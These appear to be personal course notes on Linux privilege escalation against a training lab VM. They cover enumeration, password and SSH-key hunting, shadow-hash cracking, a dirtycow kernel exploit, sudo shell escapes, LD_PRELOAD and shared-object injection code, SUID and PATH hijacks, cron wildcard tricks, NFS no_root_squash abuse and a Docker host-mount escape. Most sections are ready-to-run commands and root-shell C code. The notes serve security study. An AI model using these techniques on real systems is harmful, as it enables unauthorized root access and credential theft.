# Linux Privilege Escalation

[Challenges](Linux%20Privilege%20Escalation/Challenges%2028e293acab56804d85d7e68b76e3ffa0.md)

[https://github.com/Gr1mmie/Linux-Privilege-Escalation-Resources](https://github.com/Gr1mmie/Linux-Privilege-Escalation-Resources)

Basic Linux Privilege Escalation - [https://blog.g0tmi1k.com/2011/08/basic-linux-privilege-escalation/](https://blog.g0tmi1k.com/2011/08/basic-linux-privilege-escalation/)

Linux Privilege Escalation - [https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Methodology%20and%20Resources/Linux%20-%20Privilege%20Escalation.md](https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Methodology%20and%20Resources/Linux%20-%20Privilege%20Escalation.md)

Checklist - Linux Privilege Escalation - [https://book.hacktricks.xyz/linux-unix/linux-privilege-escalation-checklist](https://book.hacktricks.xyz/linux-unix/linux-privilege-escalation-checklist)

Sushant 747's Guide (Country dependant - may need VPN) - [https://sushant747.gitbooks.io/total-oscp-guide/content/privilege_escalation_-_linux.html](https://sushant747.gitbooks.io/total-oscp-guide/content/privilege_escalation_-_linux.html)

![image.png](Linux%20Privilege%20Escalation/image.png)

# **Initial Enumeration**

## System Enumeration

hostname
uname -a
Ex: Linux debian 2.6.32-5-amd64 #1 SMP Tue May 13 16:34:35 UTC 2014 x86_64 GNU/Linux
cat /proc/version

Ex: Linux version 2.6.32-5-amd64 (Debian 2.6.32-48squeeze6) ([jmm@debian.org](mailto:jmm@debian.org)) (gcc version 4.3.5 (Debian 4.3.5-4) ) #1 SMP Tue May 13 16:34:35 UTC 2014

lscpu #this shows how many cores and cpus, this is important as some exploits require a minimum of specs

ps aux

ps aux | grep root

## User Enumeration

whoami

id

Ex: uid=1000(TCM) gid=1000(user) groups=1000(user),24(cdrom),25(floppy),29(audio),30(dip),44(video),46(plugdev)

sudo -l #this tell us on which path we have sudo available

cat /etc/passwd

cat /etc/passwd | cut -d : -f 1 #show only the users

cat /etc/shadow

cat /etc/group

history

sudo su -

## Network Enumeration

ip a | ifconfig | ipconfig

ip route #check routes to other networks

ip neigh 

netstat -ano #what ports are open

## Password Hunting

grep --color=auto -rnw '/' -ie "PASSWORD=" --color=always 2> /dev/null

locate password | more #try other like pass, passwd or pwd

find / -name id_rsa 2> /dev/null

# **Exploring Automated Tools**

- LinPeas - [https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite/tree/master/linPEAS](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite/tree/master/linPEAS)
- LinEnum - [https://github.com/rebootuser/LinEnum](https://github.com/rebootuser/LinEnum)
- Linux Exploit Suggester - [https://github.com/mzet-/linux-exploit-suggester](https://github.com/mzet-/linux-exploit-suggester)
- Linux Priv Checker - [https://github.com/sleventyeleven/linuxprivchecker](https://github.com/sleventyeleven/linuxprivchecker)

# **Escalation Path: Kernel Exploits**

Kernel Exploits - [https://github.com/lucyoa/kernel-exploits](https://github.com/lucyoa/kernel-exploits)

![image.png](Linux%20Privilege%20Escalation/image%201.png)

### Detection

Linux VM

1. In command prompt type or upload it:

**/home/user/tools/linux-exploit-suggester/linux-exploit-suggester.sh**

2. From the output, notice that the OS is vulnerable to “dirtycow” and other exploits.

### Exploitation

Linux VM

1. In command prompt type:

**gcc -pthread /home/user/tools/dirtycow/c0w.c -o c0w**

2. In command prompt type: **./c0w**

**Disclaimer: This part takes 1-2 minutes - Please allow it some time to work.**

3. In command prompt type: **passwd**

4. In command prompt type: **id**

From here, either copy /tmp/passwd back to /usr/bin/passwd or reset your machine to undo changes made to the passwd binary

# **Escalation Path: Passwords & File Permissions**

## **Escalation via Stored Passwords**

https://swisskyrepo.github.io/InternalAllTheThings/redteam/escalation/linux-privilege-escalation/#looting-for-passwords

history

ls -la

cat .bash_history

su root

grep --color=auto -rnw '/' -ie "PASSWORD" --color=always 2> /dev/null

find . -type f -exec grep -i -I "PASSWORD" {} /dev/null \;

**Exploitation**

Linux VM

1. In command prompt type: **cat /home/user/myvpn.ovpn**

2. From the output, make note of the value of the “auth-user-pass” directive.

3. In command prompt type: **cat /etc/openvpn/auth.txt**

4. From the output, make note of the clear-text credentials.

5. In command prompt type: **cat /home/user/.irssi/config | grep -i passw**

6. From the output, make note of the clear-text credentials.

## **Escalation via Weak File Permissions**

ls -la /etc/passwd

ls -la /etc/shadow

![image.png](Linux%20Privilege%20Escalation/image%202.png)

cat /etc/passwd #allows to identify the users on the machine

cat /etc/shadow #show the password hash

If we have write access we can delete the x that marks the password on the passwd file and be able to bypass and access root. We also would be able to change the hash to another we know what it is in clear text. We also be able to change a group for a regular user into the sudo group.

Save on own machine in different files the shadow and passwd files.

gedit passwd

gedit shadow

unshadow passwd shadow #replace the “X” on the passwd file with the hash, showing an unshadow file

gedit unshadow #save only the real users from the unshadow info

hashcat.exe -m 1800 test.txt rockyou.txt -O

## **Escalation via SSH Keys**

ID RSA is a private key, that is use to login on SSH. It will connect with the Public key. 

### Detection

Linux VM

1. In command prompt type:

**find / -name authorized_keys 2> /dev/null**

2. In a command prompt type:

find / -name id_rsa 2> /dev/null

3. Note the results from both searches.

### Exploitation

Linux VM

1. Copy the contents of the discovered id_rsa file to a file on your attacker VM.

cat /backups/supersecretkeys/id_rsa

gedit id_rsa #save the key in a file on our machine

Attacker VM

1. In command prompt type: chmod 400 id_rsa

2. In command prompt type: **ssh -i id_rsa root@<ip>**

# **Escalation Path: Sudo**

## **Escalation via Sudo Shell Escaping**

GTFOBins - [https://gtfobins.github.io/](https://gtfobins.github.io/)

Linux PrivEsc Playground - [https://tryhackme.com/room/privescplayground](https://tryhackme.com/room/privescplayground)

### **Detection**

Linux VM

1. In command prompt type: **sudo -l**

2. From the output, notice the list of programs that can run via sudo.

![image.png](Linux%20Privilege%20Escalation/image%203.png)

### **Exploitation**

Linux VM

1. In command prompt type any of the following:

**sudo find /bin -name nano -exec /bin/sh \;**

**sudo awk 'BEGIN {system("/bin/bash")}'**

**echo "os.execute('/bin/sh')" > shell.nse && sudo nmap --script=shell.nse**

**sudo vim -c '!sh'**

## **Escalation via Intended Functionality**

Search for the sudo privilege escalation of the tools with sudo allowed. 

sudo apache2 -f /etc/shadow

![image.png](Linux%20Privilege%20Escalation/image%204.png)

### **Detection**

Linux VM

1. In command prompt type: **sudo -l**

2. From the output, notice the list of programs that can run via sudo.

### **Exploitation**

Linux VM

1. In command prompt type:

**sudo apache2 -f /etc/shadow**

2. From the output, copy the root hash.

Attacker VM

1. Open command prompt and type:

**echo '[Pasted Root Hash]' > hash.txt**

2. In command prompt type:

**john --wordlist=/usr/share/wordlists/nmap.lst hash.txt**

3. From the output, notice the cracked credentials.

## **Escalation via LD_PRELOAD**

### Detection

Linux VM

1. In command prompt type: **sudo -l**

2. From the output, notice that the **LD_PRELOAD** environment variable is intact.

![image.png](Linux%20Privilege%20Escalation/image%205.png)

A feature of the ld (dynamic linker), preloading a library of user specific. Meaning run sudo with that LD_Preload library before the other libraries. 

### Exploitation

1. Open a text editor  nano shell.c and type:

**#include <stdio.h>**

**#include <sys/types.h>**

**#include <stdlib.h>**

**void _init() {**

    **unsetenv("LD_PRELOAD");**

    **setgid(0);**

    **setuid(0);**

    **system("/bin/bash");**

**}**

2. Save the file as shell.c

3. In command prompt type:

gcc -fPIC -shared -o [shell.so](http://shell.so/) shell.c -nostartfiles

4. In command prompt type:

**sudo LD_PRELOAD=/home/user/shell.so apache2**

5. In command prompt type: **id**

## **Escalation via CVE-2019-14287**

Exploit-DB for CVE-2019-14287 - [https://www.exploit-db.com/exploits/47502](https://www.exploit-db.com/exploits/47502)

`sudo -u#-1 /bin/bash`

## **Escalation via CVE-2019-18634**

Exploit for CVE-2019-18634 - [https://github.com/saleemrashid/sudo-cve-2019-18634](https://github.com/saleemrashid/sudo-cve-2019-18634)

![image.png](Linux%20Privilege%20Escalation/image%206.png)

sudo -V #works on any sudo before 1.8.26

![image.png](Linux%20Privilege%20Escalation/image%207.png)

Download the exploit from the Github, compile it and upload it to the machine, run it and get root.

# **Escalation Path: SUID**

![image.png](Linux%20Privilege%20Escalation/image%208.png)

Looking for files with S permision on the root section of the permisions

![image.png](Linux%20Privilege%20Escalation/image%209.png)

find / -perm -u=s -type f 2>/dev/null

![image.png](Linux%20Privilege%20Escalation/image%2010.png)

GTFOBins - [https://gtfobins.github.io/](https://gtfobins.github.io/) search in GTFO Bins the ones that have SUID available.

# **Escalation Path: Other SUID Escalation**

## Shared Object Injection

### **Detection**

Linux VM

1. In command prompt type: **find / -type f -perm -04000 -ls 2>/dev/null**

2. From the output, make note of all the SUID binaries.

![image.png](Linux%20Privilege%20Escalation/image%2011.png)

3. In command line type:

**strace /usr/local/bin/suid-so 2>&1 | grep -i -E "open|access|no such file"**

4. From the output, notice that a .so file is missing from a writable directory.

### **Exploitation**

Linux VM

5. In command prompt type: **mkdir /home/user/.config**

6. In command prompt type: **cd /home/user/.config**

7. Open a text editor and type:

**#include <stdio.h>**

**#include <stdlib.h>**

**static void inject() __attribute__((constructor));**

**void inject() {**

    **system("cp /bin/bash /tmp/bash && chmod +s /tmp/bash && /tmp/bash -p");**

**}**

8. Save the file as **libcalc.c**

9. In command prompt type:

**gcc -shared -o /home/user/.config/libcalc.so -fPIC /home/user/.config/libcalc.c**

10. In command prompt type: **/usr/local/bin/suid-so**

11. In command prompt type: **id**

## **Binary Symlinks**

Nginx Exploit - [https://legalhackers.com/advisories/Nginx-Exploit-Deb-Root-PrivEsc-CVE-2016-1247.html](https://legalhackers.com/advisories/Nginx-Exploit-Deb-Root-PrivEsc-CVE-2016-1247.html)

This needs nginx, the vulnerability is determine by the configuration of the .log files and its permission when being created.  This requires the SUID bit activated on Sudo. 

![image.png](Linux%20Privilege%20Escalation/image%2012.png)

### **Detection**

Linux VM

1. In command prompt type: **dpkg -l | grep nginx**

2. From the output, notice that the installed nginx version is below 1.6.2-5+deb8u3.

### **Exploitation**

Linux VM – Terminal 1

1. For this exploit, it is required that the user be www-data. To simulate this escalate to root by typing: **su root**

2. The root password is **password123**

3. Once escalated to root, in command prompt type: **su -l www-data**

4. In command prompt type: **/home/user/tools/nginx/nginxed-root.sh /var/log/nginx/error.log**

5. At this stage, the system waits for logrotate to execute. In order to speed up the process, this will be simulated by connecting to the Linux VM via a different terminal.

Linux VM – Terminal 2

1. Once logged in, type: **su root**

2. The root password is **password123**

3. As root, type the following: **invoke-rc.d nginx rotate >/dev/null 2>&1**

4. Switch back to the previous terminal.

Linux VM – Terminal 1

1. From the output, notice that the exploit continued its execution.

2. In command prompt type: **id**

## **Environmental Variables**

### Scenario 1

**Detection**

Linux VM

1. In command prompt type: **find / -type f -perm -04000 -ls 2>/dev/null**

2. From the output, make note of all the SUID binaries.

3. In command prompt type: **strings /usr/local/bin/suid-env**

4. From the output, notice the functions used by the binary.

**Exploitation**

Linux VM

1. In command prompt type:

**echo 'int main() { setgid(0); setuid(0); system("/bin/bash"); return 0; }' > /tmp/service.c**

2. In command prompt type: **gcc /tmp/service.c -o /tmp/service**

3. In command prompt type: **export PATH=/tmp:$PATH**

4. In command prompt type: **/usr/local/bin/suid-env**

5. In command prompt type: **id**

### Scenario 2

**Detection**

Linux VM

1. In command prompt type: **find / -type f -perm -04000 -ls 2>/dev/null**

2. From the output, make note of all the SUID binaries.

3. In command prompt type: strings **/usr/local/bin/suid-env2**

4. From the output, notice the functions used by the binary.

**Exploitation Method #1**

Linux VM

1. In command prompt type:

**function /usr/sbin/service() { cp /bin/bash /tmp && chmod +s /tmp/bash && /tmp/bash -p; }**

2. In command prompt type:

**export -f /usr/sbin/service**

3. In command prompt type: **/usr/local/bin/suid-env2**

**Exploitation Method #2**

Linux VM

1. In command prompt type:

**env -i SHELLOPTS=xtrace PS4='$(cp /bin/bash /tmp && chown root.root /tmp/bash && chmod +s /tmp/bash)' /bin/sh -c '/usr/local/bin/suid-env2; set +x; /tmp/bash -p'**

# **Escalation Path: Capabilities**

Linux Privilege Escalation using Capabilities - [https://www.hackingarticles.in/linux-privilege-escalation-using-capabilities/](https://www.hackingarticles.in/linux-privilege-escalation-using-capabilities/)

SUID vs Capabilities - [https://mn3m.info/posts/suid-vs-capabilities/](https://mn3m.info/posts/suid-vs-capabilities/)

Linux Capabilities Privilege Escalation - [https://medium.com/@int0x33/day-44-linux-capabilities-privilege-escalation-via-openssl-with-selinux-enabled-and-enforced-74d2bec02099](https://medium.com/@int0x33/day-44-linux-capabilities-privilege-escalation-via-openssl-with-selinux-enabled-and-enforced-74d2bec02099)

Similar to SUID in concept. Privilege process by pass all the kernel permission checks. More secure than SUID. Capabilities still can be set to a point of escalation. 

## Detection

Linux VM

1. In command prompt type: getcap -r / 2>/dev/null

2. From the output, notice the value of the “cap_setuid” capability.

## Exploitation

Linux VM

1. In command prompt type:

/usr/bin/python2.6 -c 'import os; os.setuid(0); os.system("/bin/bash")'

2. Enjoy root!

# **Escalation Path: Scheduled Tasks**

Scheduled task are also called Cron Jobs. 

cat /etc/crontab

![image.png](Linux%20Privilege%20Escalation/image%2013.png)

Systemd Timers: similar to the cron jobs. 

systemctl list-timers --all

## **Cron Paths**

**Detection**

Linux VM

1. In command prompt type: **cat /etc/crontab**

2. From the output, notice the value of the “PATH” variable.

3.If we take a look on the first path ls -la /home/user  it shows that the file does not exist in there, so what if we create a malicious file on the path. 

![image.png](Linux%20Privilege%20Escalation/image%2014.png)

**Exploitation**

Linux VM

1. In command prompt type:

**echo 'cp /bin/bash /tmp/bash; chmod +s /tmp/bash' > /home/user/overwrite.sh**

2. In command prompt type: **chmod +x /home/user/overwrite.sh**

3. Wait 1 minute for the Bash script to execute. Can be check with ls -la /tmp/

4. In command prompt type: **/tmp/bash -p**

5. In command prompt type: **id**

## **Cron Wildcards**

**Detection**

Linux VM

1. In command prompt type: **cat /etc/crontab**

2. From the output, notice the script “/usr/local/bin/compress.sh”

3. In command prompt type: **cat /usr/local/bin/compress.sh**

4. From the output, notice the wildcard (*) used by ‘tar’.

![image.png](Linux%20Privilege%20Escalation/image%2015.png)

**Exploitation**

Linux VM

1. In command prompt type:

**echo 'cp /bin/bash /tmp/bash; chmod +s /tmp/bash' > runme.sh**

chmod +x runme.sh

2. **touch /home/user/--checkpoint=1**

3. **touch /home/user/--checkpoint-action=exec=sh\ runme.sh**

4. Wait 1 minute for the Bash script to execute.

5. In command prompt type: **/tmp/bash -p**

6. In command prompt type: **id**

## **Cron File Overwrites**

**Detection**

Linux VM

1. In command prompt type: **cat /etc/crontab**

2. From the output, notice the script “overwrite.sh”

3. In command prompt type: **ls -la /usr/local/bin/overwrite.sh**

4. From the output, notice the file permissions.

**Exploitation**

Linux VM

1. In command prompt type:

**echo 'cp /bin/bash /tmp/bash; chmod +s /tmp/bash' >> /usr/local/bin/overwrite.sh**

2. Wait 1 minute for the Bash script to execute.

3. In command prompt type: **/tmp/bash -p**

4. In command prompt type: **id**

# **Escalation Path: NFS Root Squashing**

**Detection**

Linux VM

1. In command line type: **cat /etc/exports**

2. From the output, notice that “no_root_squash” option is defined for the “/tmp” export.

![image.png](Linux%20Privilege%20Escalation/image%2016.png)

**Exploitation**

Attacker VM

1. Open command prompt and type: **showmount -e MACHINE_IP**

2. In command prompt type: **mkdir /tmp/1**

3. In command prompt type: **mount -o rw,vers=2 MACHINE_IP:/tmp /tmp/1**

In command prompt type:

**echo 'int main() { setgid(0); setuid(0); system("/bin/bash"); return 0; }' > /tmp/1/x.c**

4. In command prompt type: **gcc /tmp/1/x.c -o /tmp/1/x**

5. In command prompt type: **chmod +s /tmp/1/x**

Linux VM

1. In command prompt type: **/tmp/x**

2. In command prompt type: **id**

# **Escalation Path: Docker**

If user is running docker: 

docker run -v /:/mnt --rm -it bash chroot /mnt sh